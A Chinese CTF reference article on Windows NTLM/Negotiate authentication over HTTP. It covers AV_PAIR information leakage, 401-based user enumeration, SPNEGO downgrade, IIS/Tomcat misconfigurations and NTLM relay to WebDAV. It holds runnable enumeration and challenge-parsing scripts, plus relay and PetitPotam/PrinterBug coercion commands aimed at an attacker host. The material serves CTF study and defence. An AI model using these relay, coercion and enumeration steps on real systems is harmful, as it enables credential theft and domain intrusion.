---
title: Web 上的 Windows 认证：NTLM/Negotiate 协商、AV_PAIR 泄露与 relay 到 WebDAV
categories: ["web"]
topics: ["NTLM", "Kerberos", "SPNEGO", "NTLM relay", "WebDAV", "IIS Windows Authentication"]
signals: ["WWW-Authenticate: Negotiate", "WWW-Authenticate: NTLM", "NTLMSSP", "TlRMTVNTUAAB", "401 协商", "WebClient 服务"]
load_when: 题目响应头出现 WWW-Authenticate 的 Negotiate/NTLM 方案、401 三次握手、给了一段 base64 的 NTLMSSP 挑战、或需要从 Web 侧触发并中继 Windows 认证时加载
---

# Web 上的 Windows 认证：NTLM/Negotiate 协商、AV_PAIR 泄露与 relay 到 WebDAV

> **适用版本**：IIS 7.5+（Extended Protection）、Tomcat 8.5/9/10.1、Windows 10/11 与 Server 2016–2025、impacket 0.12+
> **最后更新**：2026-12-06
> **覆盖**：401 协商与 `WWW-Authenticate` 探测、NTLMSSP 消息结构、AV_PAIR 字段泄露、401 差异做用户枚举、relay 到 WebDAV 与触发链、SPNEGO 降级、IIS/Tomcat 配置错误
> **不覆盖**：AD 域渗透全流程（Kerberoasting/ESC8/ACL）见 `active-directory.md`；PetitPotam/PrinterBug 的 RPC 机制见 `pwn-windows-rpc-alpc.md`；NTLMSSP 三步与 hashcat 5600 见 `crypto-protocol-attacks.md`；IIS 通用配置错误见 `web-iis-misconfig.md`

## 识别与 Triage

三信号之一即读本文：①`WWW-Authenticate` 出现 `Negotiate` 或 `NTLM`；②请求体/头里出现 base64 的 `TlRMTVNTUAAB`（Type 1）或 `TlRMTVNTUAAC`（Type 2）；③内网页面能访问但 `401 Unauthorized` 且带 `Server: Microsoft-IIS`。

```bash
curl -si "http://$T/" | tr -d '\r' | grep -iE 'www-authenticate|^server|x-powered-by'
curl -s -o /dev/null -w '%{http_code}\n' "http://$T/" \
  -H 'Authorization: NTLM TlRMTVNTUAABAAAAB4IIogAAAAAAAAAAAAAAAAAAAAAGAbEdAAAADw=='
curl -si --ntlm -u 'anything:anything' "http://$T/" | head -20   # 看能否走完三次握手
```

| 现象 | 推断 | 下一步 |
|---|---|---|
| 只有 `Negotiate` | 启用了 SPNEGO，可能 Kerberos 也可能降级 NTLM | 发 Type 1 看回 `TlRMTVNTUAAC` 还是 `YI...` |
| `Negotiate, NTLM` 两个 | providers 里两个都开 | 可用 `NTLM` 强制走 NTLM，避 Kerberos |
| 401 但无 `WWW-Authenticate` | 认证在代理/上游，或匿名被拒 | 换 `--negotiate`，或看 `X-` 头 |
| 401 报文含 `0x8009030e` | 无可用凭据（SPN 不匹配常见） | 说明 Kerberos 失败会回落 |
| 首次 401 后第二次仍 401 | 凭据被拒 | 走枚举/爆破，不是协议问题 |
| 响应含 `remote-user`/`auth-type` | Tomcat `sendAuthInfoResponseHeaders` 开着 | 直接读用户名 |

## 核心知识点

### 1. HTTP 上的 401 协商（[MS-NTHT]）

**关键事实**：[MS-NTHT] 原文 "This protocol authentication variant works only with NTLM; the Kerberos protocol is not supported."——HTTP 上的 `Negotiate` 即使名字像 Kerberos，在 NTHT 语境下就是 NTLM 变体；真 Kerberos over HTTP 走的是 RFC 4559 的 SPNEGO，与 NTHT 不是同一份规范。

```
GET /            → 401  WWW-Authenticate: Negotiate
GET /  Authorization: Negotiate TlRMTVNTUAAB...      (Type 1 NEGOTIATE)
                 → 401  WWW-Authenticate: Negotiate TlRMTVNTUAAC...   (Type 2 CHALLENGE)
GET /  Authorization: Negotiate TlRMTVNTUAAQ...      (Type 3 AUTHENTICATE)
                 → 200
```

`curl` 用 `--ntlm`（纯 NTLM）或 `--negotiate`（SPNEGO，配 `-u user:pass` 或 `--negotiate -u :` 用当前票据）。

### 2. NTLMSSP 消息结构

| 消息 | 头部（前 12 字节） | 关键字段 |
|---|---|---|
| Type 1 NEGOTIATE | `NTLMSSP\0` + `01 00 00 00` | NegotiateFlags、DomainNameFields、WorkstationFields（总长 32B） |
| Type 2 CHALLENGE | `NTLMSSP\0` + `02 00 00 00` | TargetNameFields(12–19)、NegotiateFlags(20–23)、**ServerChallenge(24–31)**、Reserved(32–39)、**TargetInfoFields(40–47)**、Version(48–55，有 `NEGOTIATE_VERSION` 时) |
| Type 3 AUTHENTICATE | `NTLMSSP\0` + `03 00 00 00` | LM/NT Response、DomainName、UserName、Workstation、SessionKey、Flags |

base64 前 12 字符即可判型：`TlRMTVNTUAAB` = Type 1、`TlRMTVNTUAAC` = Type 2。字段三段式 `Len/MaxLen/Offset` 都是小端 uint16，偏移从消息开头算。

### 3. AV_PAIR：Type 2 里的域名泄露（[MS-NLMP] 2.2.2.1）

`TargetInfo` 是一串 `AvId(2B) + AvLen(2B) + Value(AvLen)`，以 `MsvAvEOL(0x0000)` 结尾（AvLen 必须 0），其余顺序任意：

| AvId | 名称 | 泄露内容 |
|---|---|---|
| `0x0001` | `MsvAvNbComputerName` | 服务器 NetBIOS 名（**必须存在**） |
| `0x0002` | `MsvAvNbDomainName` | NetBIOS 域名（**必须存在**） |
| `0x0003` / `0x0004` / `0x0005` | DnsComputerName / DnsDomainName / DnsTreeName | FQDN、域、森林 |
| `0x0006` | `MsvAvFlags` | `0x1` 账户受限、`0x2` 客户端在 MIC 里给完整性、`0x4` target SPN 来自不可信源 |
| `0x0007` | `MsvAvTimestamp` | FILETIME 小端，CHALLENGE 里**总是**发 |
| `0x0008` | `MsvAvSingleHost` | MachineID（含 NetBIOS/DNS 名与域） |
| `0x0009` | `MsvAvTargetName` | 目标 SPN |
| `0x000A` | `MsvAvChannelBindings` | MD5(gss_channel_bindings)，全零=无绑定 |

**CTF 价值**：一个 `401` Challenge 就能白拿域名、主机名、森林名与服务器时钟——后续爆破不需要猜域；`MsvAvTimestamp` 还能判「服务器时间与你的偏差」，Kerberos 的 5 分钟偏斜问题在这里先有线索。`MsvAvFlags & 0x2` 表示服务端要求 MIC，relay 时可能因 MIC 校验失败。

### 4. 401 差异做域用户枚举 oracle

IIS 对「用户不存在」与「密码错误」常返回不同 `401` 附加信息（`401.1` vs `401.2`，或 `WWW-Authenticate` 是否续发、`X-Powered-By` 有无变化）。判定要点：**同一路径、同一凭据格式，只变用户名**，比对 (状态码, `WWW-Authenticate` 值, 报文长度, 耗时) 四元组；存在差异即可枚举。Kerberos 侧更明显：用户不存在时 KDC 回 `KDC_ERR_C_PRINCIPAL_UNKNOWN`（`0x6`），存在但密码错回 `KDC_ERR_PREAUTH_FAILED`（`0x18`）——这是 AS-REP 枚举的原理，Web 场景只能借 `401` 报文间接观察，**需实测**。

### 5. NTLM relay 到 WebDAV

链条：**触发受害机发起 NTLM 认证 → 在中继点接住 → 转发给目标（无签名/无 EPA 的 HTTP 或 SMB）**。

- 触发面（WebDAV）：Windows 的 `WebClient`（WebDAVRedirector）允许用 UNC 路径走 HTTP，访问 `\\attacker\share\a` 会向 `attacker:80` 发起 NTLM 认证。`net start webclient` 查状态；Windows 10/11 默认 `WebClient` 为 Manual，被 `\\` 路径或 `.searchConnector-ms` 拉起。
- 中继：`impacket` 的 `ntlmrelayx.py -t http://target/ -smb2support`；HTTP 目标要求「不需要 SMB signing」这个概念不适用——HTTP 侧的要求是**目标接受 NTLM 且未强制 Extended Protection (EPA)**。
- 触发上游：PetitPotam（MS-EFSRPC `EfsRpcOpenFileRaw` 让受害机回连）、PrinterBug（MS-RPRN `RpcRemoteFindFirstPrinterChangeNotificationEx`）。机制细节见 `pwn-windows-rpc-alpc.md`。
- SMB signing 的关系只影响 **SMB→SMB** 中继；把 SMB 认证中继到 **HTTP**（IIS/ADCS Web 注册）不受 signing 约束，这也是 ESC8 成立的原因（见 `active-directory.md`）。

### 6. SPNEGO 降级到 NTLM

`Authorization: Negotiate <SPNEGO negTokenInit>` 里可同时携带 Kerberos 与 NTLM 作为候选机制（RFC 4178）。服务端按 providers 顺序尝试：IIS 默认 `Negotiate` 在前、`NTLM` 在后；SPN 不匹配 / 无票据 / DC 不可达时 Negotiate 内部回落 NTLM。**攻击者能做的是把响应头改成只发 `WWW-Authenticate: NTLM`**，客户端于是只能用 NTLM——这就是「降级」，也是为什么用 `--ntlm` 更可控。反向：若服务端只发 `Negotiate` 且你拿不到票据，会看到 `0x8009030e`（无凭据）。

### 7. IIS Windows Authentication 配置

默认 `<windowsAuthentication enabled="false" />`，providers 顺序**默认就是** `Negotiate` 然后 `NTLM`。CTF 常见错配：

| 配置项 | 默认 | 攻击含义 |
|---|---|---|
| `enabled` | `false` | 必须同时**关 Anonymous**，否则永远 200 不触发 401 |
| `authPersistNonNTLM` | `false` | `true` 时同一 TCP 连接只认证一次并缓存票据 → 连接复用即免认证 |
| `authPersistSingleRequest` | `false` | `true` 时每请求重认证；逆向看是「复用失效」 |
| `useKernelMode` | **`true`** | 关掉会影响 Kerberos 与自定义 app pool 身份 |
| `extendedProtection` | `Off` | `Required` 时 channel binding 校验 → relay 直接失败；`Accept` 兼容旧客户端 |
| providers 顺序 | `Negotiate, NTLM` | 只留 `NTLM` = 强制降级，relay 成功率最高 |

官方说明：IIS 7 装好并启用 Windows 认证后「the default protocol is Kerberos」；代理不支持 NTLM（原文 "HTTP proxy connections, which are not supported by NTLM"）——所以 relay 时**不要挂代理**。

### 8. Tomcat / Spring 的 SPNEGO

Tomcat 侧是 Valve，类名必须为 `org.apache.catalina.authenticator.SpnegoAuthenticator`，配 `loginConfigName=com.sun.security.jgss.krb5.accept`。安全相关属性：

| 属性 | 默认 | 说明 |
|---|---|---|
| `allowCorsPreflight` | `never` | `always`/`filter` 时疑似 CORS 预检**可以绕过认证器** → 认证面被绕过 |
| `sendAuthInfoResponseHeaders` | `false` | 回 `remote-user`/`auth-type` 头 → 直接读用户名 |
| `cache` | `true` | 缓存已认证主体 |
| `storeDelegatedCredential` | `true` | 委托凭据放 `org.apache.catalina.realm.GSS_CREDENTIAL` request attribute |
| `noKeepAliveUserAgents` | 无 | 正则（如 `.*Chrome.*`），命中则断连接 |
| `alwaysUseSession` | `false` | 无 session 时每请求重认证 |

Spring Security 侧对应 `SpnegoEntryPoint`/`KerberosServiceAuthenticationProvider` 一类组件，具体类名与方法随版本变化——**需实测**，判断依据仍是响应头与 `401` 语义。

### 9. 「给了 NTLM 挑战」的做题路径

1. base64 解码 Type 2 → 读 AvId 拿域/主机名/时间戳。
2. 用域名做 `username` 候选集，打 `401` oracle 枚举（或转 SMB/LDAP 枚举）。
3. 拿到凭据：`--ntlm -u 'DOMAIN\user:pass'` 直连；只有 hash 时 pass-the-hash（NTLM 天然支持，无需破解）。
4. 或者不打密码：起 `ntlmrelayx.py` 指向目标，再用 WebDAV/PetitPotam 让受害机回连。
5. 若目标是 ADCS Web 注册 → ESC8（见 `active-directory.md`）；若是 SMB → 先判 signing。

## 攻击链与解题流程

### Step 1：抓认证方案与是否有 401

**目的**：区分「表单登录」与「Windows 集成认证」，后者才有 NTLM 面。

```bash
curl -si "http://$T/" | tr -d '\r' | grep -iE 'HTTP/|www-authenticate|server'
curl -si "http://$T/" -H 'Authorization: NTLM TlRMTVNTUAABAAAAB4IIogAAAAAAAAAAAAAAAAAAAAAGAbEdAAAADw==' | head -20
```

**失败分支**：永远 200 → Anonymous 开着，先找需认证的子路径（`/admin`、`/api`、`/owa`）；返回 `Negotiate ` 空值且无 base64 → 只要 Kerberos，先 `kinit` 或改打 `NTLM` 方案；405/404 → 该路径不做认证。

### Step 2：解析 Type 2 拿域信息

**目的**：把「未知域」变成「已知域 + 主机名 + 时钟」。

```bash
python3 ntlm_chal.py --url "http://$T/"
```

**失败分支**：拿不到 Type 2（直接 401 结束）→ 服务端要求先建立 TCP 复用，改 `--ntlm` 让 curl 自己握手；AV_PAIR 只有 EOL → 极简实现，域名得从 `TargetName` 字段或 `Server` 头推。

### Step 3：枚举/取凭据

**目的**：把域信息换成可用身份。

```bash
curl -s -o /dev/null -w '%{http_code}\n' "http://$T/" --ntlm -u "DOMAIN\\$u:wrongpass"
curl -s -o /dev/null -w '%{http_code}\n' "http://$T/" --ntlm -u "DOMAIN\\user:pass"
```

**失败分支**：全部 401 且报文一致 → 无 oracle，转 SMB/LDAP 枚举或直接 relay；`401.2` 恒定 → 匿名被禁但凭据格式被拒，检查是否需要 `DOMAIN\user` 而非 `user@domain`；只给 hash → 别爆破，用 impacket 的 pass-the-hash（`smbclient.py -hashes :NTHASH`）。

### Step 4：relay 到目标

**目的**：不破解也拿到会话。

```bash
ntlmrelayx.py -t "http://$T/" -smb2support -debug      # 等服务端强制认证
# 另一侧触发（二选一，机制见 pwn-windows-rpc-alpc.md）
python3 PetitPotam.py <attacker-ip> <victim-ip>
python3 printerbug.py DOMAIN/user:pass@<victim-ip> <attacker-ip>
```

**失败分支**：`STATUS_ACCESS_DENIED` → 目标开了 EPA `Required`，relay 不可行；`SMB signing required` → 那是 SMB 目标，换 HTTP/ADCS 目标；触发无回连 → 受害机 `WebClient` 未启动且不能远程拉起，改用 PrinterBug 或 `.library-ms`/`.searchConnector-ms` 钓鱼。

### Step 5：判定是否被降级 / 是否需要 Kerberos

**目的**：确认题目环境是纯 NTLM 还是 SPNEGO 协商，决定工具选择。

```bash
curl -si --negotiate -u : "http://$T/" | head -15      # 有票据时看是否 200
klist                                                   # Linux 看当前票据
```

**失败分支**：`--negotiate` 得到 `0x8009030e` → 无票据或 SPN 不对（`HTTP/host` 形式）；服务端只发 `NTLM` → 已注定走 NTLM，别再折腾 Kerberos。

## 常见变体与绕过

| 变体 | 触发条件 | 要点 |
|---|---|---|
| 只发 `WWW-Authenticate: NTLM` | 服务端 providers 只留 NTLM | 强制降级，relay/爆破最省事 |
| 只发 `Negotiate` | 默认 IIS 顺序 | 无票据时回 `0x8009030e`，可尝试改头注入 NTLM |
| EPA `Required` | 加固过的 IIS | channel binding 校验，relay 失败；只能直连爆破 |
| EPA `Accept` | 兼容旧客户端 | 不带 CBT 的 relay 仍可用 |
| `authPersistNonNTLM=true` | 老应用为性能开启 | 同 TCP 连接只认证一次，连接复用免认证 |
| WebDAV 触发（`\\attacker\share`） | 受害机 `WebClient` 可拉起 | 走 80/443 出网，易穿越防火墙 |
| PetitPotam 触发 | 域内主机可访问 EFSRPC | 无需用户交互，详见 `pwn-windows-rpc-alpc.md` |
| PrinterBug 触发 | 打印后台服务在跑 | 需一个域内低权账号 |
| 401 差异用户枚举 | 域控/IIS 不回统一报文 | 比对状态码+报文长度+耗时四元组 |
| NTLMv1 降级 | `LmCompatibilityLevel<3` | 挑战固定可预计算，crack.sh 秒破 |
| Tomcat `allowCorsPreflight=always` | SPNEGO Valve 默认 `never` 被改 | 预检请求绕过认证器 → 未认证访问 |
| `sendAuthInfoResponseHeaders=true` | Tomcat 在反代后 | 响应带 `remote-user`，直接得用户名 |
| 匿名 + 集成认证并存 | 未关 Anonymous | 永远 200，不产生 401，NTLM 面无从触发 |

## 工具与脚本模板

| 工具 | 版本 | 用途 | 备注 |
|---|---|---|---|
| `curl` | 7.80+ | `--ntlm`/`--negotiate` 走完三次握手 | 编进 NTLM 与 GSSAPI 才可用 |
| `impacket` | 0.12+ | `ntlmrelayx.py`、`smbclient.py`、`PetitPotam.py` | `pip install impacket` |
| `python3` | 3.9+ | 解析 Type 2 / 401 oracle | 仅标准库 `base64`/`struct`/`urllib` |
| `hashcat` | 6.x | 破解 NetNTLMv2 | 模式 `5600`；见 `crypto-protocol-attacks.md` |

**脚本 1：`ntlm_chal.py`（取 Type 2 并解析 AV_PAIR）**

```python
#!/usr/bin/env python3
# usage: python3 ntlm_chal.py --url http://10.0.0.5/
import argparse, base64, struct, urllib.request, urllib.error

T1 = base64.b64decode("TlRMTVNTUAABAAAAB4IIogAAAAAAAAAAAAAAAAAAAAAGAbEdAAAADw==")
AV = {0x0001: "NbComputerName", 0x0002: "NbDomainName", 0x0003: "DnsComputerName",
      0x0004: "DnsDomainName", 0x0005: "DnsTreeName", 0x0006: "Flags",
      0x0007: "Timestamp", 0x0008: "SingleHost", 0x0009: "TargetName",
      0x000A: "ChannelBindings"}

def get_challenge(url):
    req = urllib.request.Request(url, headers={"Authorization": "NTLM " + base64.b64encode(T1).decode()})
    try:
        urllib.request.urlopen(req, timeout=5)
        return None                      # 直接 200：不需要认证
    except urllib.error.HTTPError as e:
        h = e.headers.get("WWW-Authenticate", "")
        if " " not in h:
            return None
        return base64.b64decode(h.split(" ", 1)[1])

def parse(msg):
    assert msg[:8] == b"NTLMSSP\x00", "not NTLMSSP"
    mtype = struct.unpack("<I", msg[8:12])[0]
    out = {"type": mtype, "flags": hex(struct.unpack("<I", msg[20:24])[0])}
    if mtype != 2:
        return out
    out["server_challenge"] = msg[24:32].hex()
    ln, _, off = struct.unpack("<HHI", msg[40:48])
    ti, i = msg[off:off + ln], 0
    while i + 4 <= len(ti):
        avid, avlen = struct.unpack("<HH", ti[i:i + 4]); i += 4
        if avid == 0:
            break
        val = ti[i:i + avlen]; i += avlen
        name = AV.get(avid, hex(avid))
        if avid == 0x0007 and avlen == 8:
            ft = struct.unpack("<Q", val)[0]
            val = f"{ft} (FILETIME; /1e7-11644473600 = unix)"
        else:
            try: val = val.decode("utf-16-le")
            except Exception: val = val.hex()
        out[name] = val
    return out

ap = argparse.ArgumentParser(); ap.add_argument("--url", required=True)
msg = get_challenge(ap.parse_args().url)
print(parse(msg) if msg else "no NTLM challenge (200 or no header)")
```

**脚本 2：401 oracle 枚举（存在性判定）**

```bash
# 只变用户名，比对四元组；存在/不存在有差异即可枚举
while read -r u; do
  out=$(curl -s -o /dev/null -w '%{http_code} %{size_download} %{time_total}' \
        "$T/" --ntlm -u "DOMAIN\\$u:DefinitelyWrong!123" 2>/dev/null)
  echo "$out $u"
done < users.txt | sort | uniq -c -w 12 | sort -rn | head
```

## 易错点与验证

| 易错点 | 症状 | 验证方法 |
|---|---|---|
| 以为 `Negotiate` 一定走 Kerberos | 无票据却期待成功 | [MS-NTHT] 原文：NTHT 只支持 NTLM；看回包是 `TlRMTVNTUAAC` 还是 SPNEGO |
| 把 base64 当加密 | 以为解不出 | 它就是明文字段容器，`base64 -d` 即可 |
| `curl` 没编 NTLM | `--ntlm` 报 unknown option | `curl -V` 看是否含 NTLM/GSS-API |
| 匿名没关就找 NTLM | 永远 200 | 请求 `/admin` 等受保护路径，或查 `anonymousAuthentication enabled` |
| 401 与 403 混用同一 oracle | 结论矛盾 | 403 是已认证但无权限，401 是未认证 |
| 以为 SMB signing 影响 HTTP relay | 误判 relay 不可行 | signing 只约束 SMB→SMB；HTTP 看 EPA |
| 挂代理做 relay | NTLM 握手断在代理 | 官方：代理不支持 NTLM；`--noproxy '*'` |
| Type 2 域名带 NULL 结尾 | 打印出乱码/多余字符 | Unicode 字段**非 null 结尾**，按 AvLen 截 |
| 时钟偏差导致 Kerberos 失败 | `KRB_AP_ERR_SKEW` | 与 `MsvAvTimestamp` 对齐，或 `ntpdate` |
| 有 hash 却去爆破 | 浪费时间 | NTLM 支持 pass-the-hash，直接用 NT hash |
| 忽略 `authPersistSingleRequest` | 复用会话失效 | 每请求重认证；改长连接复用 |
| Tomcat 预检绕过没试 | 只看到 401 | 造 `OPTIONS` + `Origin`，看 `allowCorsPreflight` 行为 |
| 直接对 401 报文做正则 | 匹配到别的头 | 只取 `WWW-Authenticate` 值，按 scheme 分流 |

## 进阶方向

- **NTLM 到 Kerberos 的桥**：`ntlmrelayx.py` 的 RBCD/LDAP 攻击把 NTLM 中继转成 Kerberos 票据，接 `active-directory.md` 的 ESC8。
- **Drop-the-MIC / CVE-2019-1040**：剥离 MIC 让 relay 绕过 `MsvAvFlags & 0x2`，判定点在 Type 3 的 MIC 字段。
- **WebDAV 之外的触发面**：`.library-ms`、`.searchConnector-ms`、Office 的 `\\` 引用，都是「让客户端自动发 NTLM」的思路。
- **EPA 的绕过边界**：`Required` + 无 CBT 时的失败点在哪一层（TLS 终止 vs 应用层），决定能否用反代剥离。
- **Tomcat/Spring SPNEGO 的攻击面**：`allowCorsPreflight`、`sendAuthInfoResponseHeaders` 与反代头的信任链。

## 参考来源

1. Microsoft — [MS-NTHT] NTLM Over HTTP Protocol（"works only with NTLM; Kerberos not supported"） — https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-ntht/f09cf6e1-529e-403b-a8a5-7368ee096a6a（访问于 2026-12-06）
2. Microsoft — [MS-NLMP] 2.2.2.1 AV_PAIR（AvId 全表、MsvAvEOL 约束） — https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-nlmp/83f5e789-660d-4781-8491-5f8c6641f75e（访问于 2026-12-06）
3. Microsoft IIS — Windows Authentication 配置（providers 顺序、`useKernelMode`、EPA） — https://learn.microsoft.com/en-us/iis/configuration/system.webserver/security/authentication/windowsauthentication/（访问于 2026-12-06）
4. Apache Tomcat 10.1 — Valve 配置（`SpnegoAuthenticator` 属性） — https://tomcat.apache.org/tomcat-10.1-doc/config/valve.html（访问于 2026-12-06）
5. RFC 4559 — HTTP Negotiate（SPNEGO） — https://datatracker.ietf.org/doc/html/rfc4559（访问于 2026-12-06）
6. RFC 4178 — SPNEGO 协商机制 — https://datatracker.ietf.org/doc/html/rfc4178（访问于 2026-12-06）
7. fortra/impacket — `ntlmrelayx.py`/`smbclient.py`/`PetitPotam.py` — https://github.com/fortra/impacket（访问于 2026-12-06）
